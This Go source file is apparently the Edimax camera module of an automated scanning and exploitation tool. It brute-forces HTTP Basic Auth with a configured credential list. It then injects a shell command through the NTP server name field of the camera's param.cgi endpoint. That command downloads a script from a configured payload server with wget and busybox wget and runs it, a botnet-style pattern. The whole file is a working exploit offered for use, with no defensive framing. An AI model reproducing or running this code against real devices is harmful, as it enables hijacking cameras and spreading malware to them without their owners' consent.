package camera

import (
	"encoding/base64"
	"errors"
	"fmt"
	"log"
	"net/http"
	"net/url"
	"scanner/config"
	"scanner/exploits/utils"
	"strings"
	"sync"
	"time"
)

func edimaxCommand(target, credit, command string) error {
	form := url.Values{}
	form.Add("action", "update")
	form.Add("ipcamSource", "/ntp.asp?r=20130724")
	form.Add("NTP_enable", "1")
	form.Add("NTP_serverName", fmt.Sprintf(";$(%s)", command))
	form.Add("NTP_tzCityNo", "16")
	form.Add("NTP_tzMinute", "0")
	form.Add("NTP_daylightSaving", "0")

	req, err := http.NewRequest("POST", fmt.Sprintf("http://%s/camera-cgi/admin/param.cgi", target), strings.NewReader(form.Encode()))
	if err != nil {
		return fmt.Errorf("new request error: %w", err)
	}

	req.Header.Set("User-Agent", "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:76.0) Gecko/20100101 Firefox/76.0")
	req.Header.Set("Accept-Language", "en-GB,en;q=0.5")
	req.Header.Set("Accept-Encoding", "gzip, deflate")
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.Header.Set("Authorization", fmt.Sprintf("Basic %s", credit))

	client := &http.Client{
		Timeout: 5 * time.Second,
	}

	resp, err := client.Do(req)
	if err != nil {
		return fmt.Errorf("do error: %w", err)
	}
	defer resp.Body.Close()

	if resp.StatusCode != 200 {
		return errors.New("failed exploit")
	}

	return nil
}

func NewEdimax(wg *sync.WaitGroup, target string) {
	defer wg.Done()
	fmt.Printf("[+] found edimax network camera: %s\n", target)

	var credits []string
	for _, credit := range config.Credits {
		credits = append(credits, base64.StdEncoding.EncodeToString([]byte(credit)))
	}

	command := fmt.Sprintf("cd+/tmp;rm+-rf+%s;wget+http://%s/%s;busybox+wget+http://%s/%s;sh+%s+edimax;", config.Script, config.PayloadServer, config.Script, config.PayloadServer, config.Script, config.Script)
	for _, credit := range credits {
		err := utils.TryBasicAuth(target, credit)
		if err != nil {
			continue
		}

		err = edimaxCommand(target, credit, command)
		if err != nil {
			return
		}

		log.Printf("[*] exploited edimax network camera: %s\n", target)
	}
}
